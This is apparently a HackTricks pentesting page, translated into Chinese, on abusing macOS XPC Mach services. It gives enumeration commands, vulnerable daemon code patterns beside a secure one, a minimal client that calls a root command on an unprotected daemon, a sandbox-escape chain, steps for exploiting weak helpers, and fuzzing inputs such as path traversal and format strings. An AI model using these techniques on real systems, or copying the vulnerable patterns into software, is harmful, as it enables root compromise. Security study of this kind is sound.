# <span class="translation-source-anchor" id="macos-xpc-mach-services-滥用"></span><span class="translation-source-anchor" id="macos-xpc-mach-services-abuse"></span>macOS XPC Mach 服务滥用

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>基本信息

**XPC**（跨进程通信）是 macOS 上的主要 IPC 机制。系统守护进程会公开 **Mach 服务**——由 `launchd` 注册的命名端口——其他进程可通过 `NSXPCConnection` 连接到这些服务。<sup>[[1]](#references)</sup>

每个带有 `MachServices` 键的 **LaunchDaemon** 和 **LaunchAgent** plist 都会注册一个或多个命名 Mach 端口。这些是系统范围的 XPC 端点，任何进程都可以尝试连接。<sup>[[2]](#references)</sup>

> [!WARNING]
> XPC Mach 服务是 macOS 上**最大的本地权限提升攻击面**。近年来，大多数本地 root 漏洞利用都通过 LaunchDaemons 中存在漏洞的 XPC 服务实现。root 守护进程中每个暴露的方法都可能成为权限提升途径。

### <span class="translation-source-anchor" id="architecture"></span>架构

```
Client Process (user context)
    ↓ NSXPCConnection / xpc_connection_create_mach_service()
    ↓ Mach message via launchd
Daemon Process (root context)
    ↓ Receives XPC message
    ↓ (Should verify client identity / entitlements)
    ↓ Performs privileged operation
```

## <span class="translation-source-anchor" id="enumeration"></span>枚举

### <span class="translation-source-anchor" id="查找提供-mach-services-的-daemons"></span><span class="translation-source-anchor" id="finding-daemons-with-mach-services"></span>查找具有 Mach 服务的守护进程

```bash
# Find all LaunchDaemons with MachServices
find /Library/LaunchDaemons /System/Library/LaunchDaemons -name "*.plist" -exec sh -c '
  plutil -p "{}" 2>/dev/null | grep -q "MachServices" && echo "{}"
' \; 2>/dev/null

# List active Mach services
sudo launchctl dumpstate 2>/dev/null | grep -E "name = " | sort -u | head -50

# List all launchd services
launchctl list

# Check a specific daemon's Mach services
plutil -p /Library/LaunchDaemons/com.example.daemon.plist 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT e.path, e.privileged, e.isDaemon
FROM executables e
WHERE e.isDaemon = 1
ORDER BY e.privileged DESC
LIMIT 50;"
```

### <span class="translation-source-anchor" id="枚举-xpc-interfaces"></span><span class="translation-source-anchor" id="enumerating-xpc-interfaces"></span>枚举 XPC 接口

识别出守护进程后，对其 XPC 接口进行逆向工程：

```bash
# Find the protocol definition in the binary
strings /path/to/daemon | grep -i "protocol\|interface\|xpc\|method"

# Use class-dump to extract ObjC protocol definitions
class-dump /path/to/daemon | grep -A20 "@protocol"

# Check for XPC service bundles inside app bundles
find /Applications -path "*/XPCServices/*.xpc" 2>/dev/null
```

## <span class="translation-source-anchor" id="xpc-client-verification-vulnerabilities"></span>XPC 客户端验证漏洞

XPC 服务中最常见的漏洞类型是 **客户端验证不足**。守护进程应验证：

1. 连接进程的 **代码签名**
2. 连接进程的 **权限属性**
3. **审计令牌**（而不是可能被重复使用的 PID）

### <span class="translation-source-anchor" id="vulnerable-pattern-no-verification"></span>易受攻击的模式：未进行验证

```objc
// VULNERABLE — daemon accepts any connection
- (BOOL)listener:(NSXPCListener *)listener
    shouldAcceptNewConnection:(NSXPCConnection *)newConnection {
    newConnection.exportedInterface = [NSXPCInterface interfaceWithProtocol:@protocol(MyProtocol)];
    newConnection.exportedObject = self;
    [newConnection resume];
    return YES; // No verification!
}
```

### <span class="translation-source-anchor" id="漏洞模式基于-pid-的验证竞态条件"></span><span class="translation-source-anchor" id="vulnerable-pattern-pid-based-verification-race-condition"></span>易受攻击的模式：基于 PID 的验证（竞态条件）

```objc
// VULNERABLE — PID can be reused between check and use
- (BOOL)listener:(NSXPCListener *)listener
    shouldAcceptNewConnection:(NSXPCConnection *)newConnection {
    pid_t pid = newConnection.processIdentifier;
    // Attacker can win race: spawn legitimate process → get PID → kill it → exploit process reuses PID
    if ([self isAuthorizedPID:pid]) {
        [newConnection resume];
        return YES;
    }
    return NO;
}
```

### <span class="translation-source-anchor" id="安全模式audit-token-verification"></span><span class="translation-source-anchor" id="secure-pattern-audit-token-verification"></span>安全模式：审计令牌验证

```objc
// SECURE — Uses audit token which cannot be spoofed
- (BOOL)listener:(NSXPCListener *)listener
    shouldAcceptNewConnection:(NSXPCConnection *)newConnection {
    audit_token_t token = newConnection.auditToken;
    
    // Verify code signature via audit token
    SecCodeRef code = NULL;
    NSDictionary *attributes = @{(__bridge NSString *)kSecGuestAttributeAudit: 
        [NSData dataWithBytes:&token length:sizeof(token)]};
    SecCodeCopyGuestWithAttributes(NULL, (__bridge CFDictionaryRef)attributes, 
                                   kSecCSDefaultFlags, &code);
    
    // Verify the signature matches expected signing identity
    SecRequirementRef requirement = NULL;
    SecRequirementCreateWithString(
        CFSTR("identifier \"com.apple.expected\" and anchor apple"), 
        kSecCSDefaultFlags, &requirement);
    
    OSStatus status = SecCodeCheckValidity(code, kSecCSDefaultFlags, requirement);
    if (status == errSecSuccess) {
        [newConnection resume];
        return YES;
    }
    return NO;
}
```

## <span class="translation-source-anchor" id="攻击连接到未受保护的-xpc-services"></span><span class="translation-source-anchor" id="attack-connecting-to-unprotected-xpc-services"></span>攻击：连接到未受保护的 XPC 服务

```objc
// Minimal XPC client — connect to a LaunchDaemon's Mach service
#import <Foundation/Foundation.h>

@protocol VulnDaemonProtocol
- (void)runCommandAsRoot:(NSString *)command withReply:(void (^)(NSString *))reply;
@end

int main(void) {
    @autoreleasepool {
        NSXPCConnection *conn = [[NSXPCConnection alloc]
            initWithMachServiceName:@"com.example.vulndaemon"
            options:NSXPCConnectionPrivileged];
        
        conn.remoteObjectInterface = [NSXPCInterface 
            interfaceWithProtocol:@protocol(VulnDaemonProtocol)];
        
        [conn resume];
        
        id<VulnDaemonProtocol> proxy = [conn remoteObjectProxyWithErrorHandler:^(NSError *error) {
            NSLog(@"Connection error: %@", error);
        }];
        
        // If the daemon doesn't verify our identity, this works:
        [proxy runCommandAsRoot:@"id" withReply:^(NSString *result) {
            NSLog(@"Result: %@", result);
            // Output: uid=0(root)
        }];
        
        [[NSRunLoop currentRunLoop] run];
    }
}
```

## <span class="translation-source-anchor" id="attack-xpc-object-deserialization"></span>攻击：XPC 对象反序列化

接受复杂对象（符合 `NSSecureCoding`）的 XPC 服务可能容易受到 **反序列化攻击**：

```objc
// If the daemon accepts NSObject subclasses via XPC:
// An attacker can send a crafted object that triggers:
// 1. Type confusion (wrong class instantiated)
// 2. Path traversal (filename objects with ../)
// 3. Format string bugs (string objects as format arguments)
// 4. Integer overflow (large numeric values)
```

## <span class="translation-source-anchor" id="mach-lookup-sandbox-exceptions"></span>Mach 查找沙盒例外

### <span class="translation-source-anchor" id="how-exceptions-enable-sandbox-escape"></span>例外如何实现沙盒逃逸

沙盒应用通常只能与自己的 XPC 服务通信。不过，**mach-lookup 例外**允许访问系统范围的服务：

```xml
<!-- Entitlement granting mach-lookup exception -->
<key>com.apple.security.temporary-exception.mach-lookup.global-name</key>
<array>
    <string>com.apple.system.opendirectoryd.api</string>
    <string>com.apple.SecurityServer</string>
    <string>com.apple.CoreServices.coreservicesd</string>
</array>
```

### <span class="translation-source-anchor" id="finding-applications-with-broad-exceptions"></span>查找具有广泛例外的应用程序

```bash
# Find sandboxed apps with mach-lookup exceptions
find /Applications -name "*.app" -exec sh -c '
  binary="$1/Contents/MacOS/$(defaults read "$1/Contents/Info.plist" CFBundleExecutable 2>/dev/null)"
  [ -f "$binary" ] && {
    ents=$(codesign -d --entitlements - "$binary" 2>&1)
    echo "$ents" | grep -q "mach-lookup" && {
      echo "=== $(basename "$1") ==="
      echo "$ents" | grep -B1 -A10 "mach-lookup"
    }
  }
' _ {} \; 2>/dev/null
```

### <span class="translation-source-anchor" id="sandbox-逃逸链"></span><span class="translation-source-anchor" id="sandbox-escape-chain"></span>沙盒逃逸链

```
1. Compromise sandboxed app (e.g., via renderer exploit in browser/email)
2. Enumerate mach-lookup exceptions from entitlements
3. Connect to each reachable system daemon
4. Fuzz the daemon's XPC interface for vulnerabilities
5. Exploit a daemon bug → code execution outside the sandbox
6. Escalate from daemon's privilege level (often root)
```

## <span class="translation-source-anchor" id="特权-helper-工具smjobbless"></span><span class="translation-source-anchor" id="privileged-helper-tools-smjobbless"></span>特权辅助工具 (SMJobBless)

### <span class="translation-source-anchor" id="how-they-work"></span>工作原理

`SMJobBless` 会安装一个通过 launchd 以 root 身份运行的特权辅助程序。该辅助程序通过 XPC 与其父应用通信：

```
App (user context) ←→ XPC ←→ Helper (root via launchd)
```

### <span class="translation-source-anchor" id="常见漏洞弱授权"></span><span class="translation-source-anchor" id="common-vulnerability-weak-authorization"></span>常见漏洞：授权机制薄弱

```objc
// Many helpers check authorization but:
// 1. Don't verify WHO is connecting (any process can connect)
// 2. Use rights that any admin can obtain
// 3. Cache authorization decisions

// VULNERABLE helper pattern:
- (void)performPrivilegedAction:(NSString *)action
                  authorization:(NSData *)authData
                      withReply:(void (^)(BOOL))reply {
    AuthorizationRef auth;
    AuthorizationCreateFromExternalForm(
        (AuthorizationExternalForm *)authData.bytes, &auth);
    
    // Only checks if caller has generic admin right
    // But doesn't verify the caller is the app that installed the helper!
    AuthorizationItem item = {kAuthorizationRightExecute, 0, NULL, 0};
    AuthorizationRights rights = {1, &item};
    
    if (AuthorizationCopyRights(auth, &rights, NULL, 
            kAuthorizationFlagDefaults, NULL) == errAuthorizationSuccess) {
        // Performs action as root...
        reply(YES);
    }
}
```

### <span class="translation-source-anchor" id="利用弱-helper"></span><span class="translation-source-anchor" id="exploiting-weak-helpers"></span>利用脆弱的辅助程序

```bash
# 1. Find installed privileged helpers
ls /Library/PrivilegedHelperTools/

# 2. Find their LaunchDaemon plists
ls /Library/LaunchDaemons/ | grep -v "com.apple"

# 3. Check the helper's XPC interface
class-dump /Library/PrivilegedHelperTools/com.example.helper | grep -A20 "@protocol"

# 4. Check if the parent app properly verifies connections
strings /Library/PrivilegedHelperTools/com.example.helper | grep -i "codesign\|requirement\|anchor\|audit"
# If no code-signing verification strings → likely vulnerable
```

## <span class="translation-source-anchor" id="xpc-fuzzing"></span>XPC 模糊测试

```bash
# Basic XPC fuzzing approach:

# 1. Identify the target service and protocol
plutil -p /Library/LaunchDaemons/com.example.daemon.plist
class-dump /path/to/daemon

# 2. For each exposed method, test:
#    - NULL arguments
#    - Empty strings
#    - Very long strings (buffer overflow)
#    - Path traversal strings (../../etc/passwd)
#    - Format strings (%n%n%n%n)
#    - Integer boundary values (INT_MAX, -1, 0)
#    - Unexpected object types (send NSDictionary where NSString expected)

# 3. Monitor for crashes
log stream --predicate 'process == "daemon-name" AND (eventMessage CONTAINS "crash" OR eventMessage CONTAINS "fault")'
```

## <span class="translation-source-anchor" id="现实世界中的-cve"></span><span class="translation-source-anchor" id="real-world-cves"></span>真实世界中的 CVE

| CVE | 描述 |
|---|---|
| CVE-2023-41993 | XPC 服务反序列化漏洞 |
| CVE-2022-22616 | 通过滥用 XPC 服务绕过 Gatekeeper |
| CVE-2021-30657 | Sysmond XPC 权限提升 |
| CVE-2020-9839 | 系统守护进程中的 XPC 竞态条件 |
| CVE-2019-8802 | 特权辅助工具缺少客户端验证<sup>[[5]](#references)</sup> |
| CVE-2023-32369 | Migraine — 通过 `systemmigrationd` XPC 绕过 SIP<sup>[[3]](#references)</sup> |
| CVE-2022-26712 | PackageKit XPC root 权限提升<sup>[[4]](#references)</sup> |

## <span class="translation-source-anchor" id="enumeration-script"></span>枚举脚本

```bash
#!/bin/bash
echo "=== XPC Mach Services Security Audit ==="

echo -e "\n[*] Third-party privileged helpers:"
for helper in /Library/PrivilegedHelperTools/*; do
  [ -f "$helper" ] || continue
  echo "  $helper"
  codesign -dvv "$helper" 2>&1 | grep "Authority\|TeamIdentifier" | sed 's/^/    /'
done

echo -e "\n[*] Third-party LaunchDaemons with MachServices:"
for plist in /Library/LaunchDaemons/*.plist; do
  plutil -p "$plist" 2>/dev/null | grep -q "MachServices" && {
    echo "  $plist"
    plutil -p "$plist" | grep -A5 "MachServices" | sed 's/^/    /'
  }
done

echo -e "\n[*] User LaunchAgents with MachServices:"
for plist in ~/Library/LaunchAgents/*.plist; do
  plutil -p "$plist" 2>/dev/null | grep -q "MachServices" && {
    echo "  $plist"
    plutil -p "$plist" | grep -A5 "MachServices" | sed 's/^/    /'
  }
done
```

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Apple Developer — XPC 服务](https://developer.apple.com/library/archive/documentation/MacOSX/Conceptual/BPSystemStartup/Chapters/CreatingXPCServices.html)
- [2] [Apple Developer — 守护进程和服务编程指南](https://developer.apple.com/library/archive/documentation/MacOSX/Conceptual/BPSystemStartup/Chapters/Introduction.html)
- [3] [新的 macOS 漏洞 Migraine 可能绕过系统完整性保护 — Microsoft Security Blog](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [4] [CVE-2022-26712：SIP 绕过漏洞的 POC 短到甚至可以发推文](https://jhftss.github.io/CVE-2022-26712-The-POC-For-SIP-Bypass-Is-Even-Tweetable/)
- [5] [Objective-See — XPC 客户端验证和 Rootpipe](https://objective-see.org/blog/blog_0x3E.html)

{{#include ../../../banners/hacktricks-training.md}}
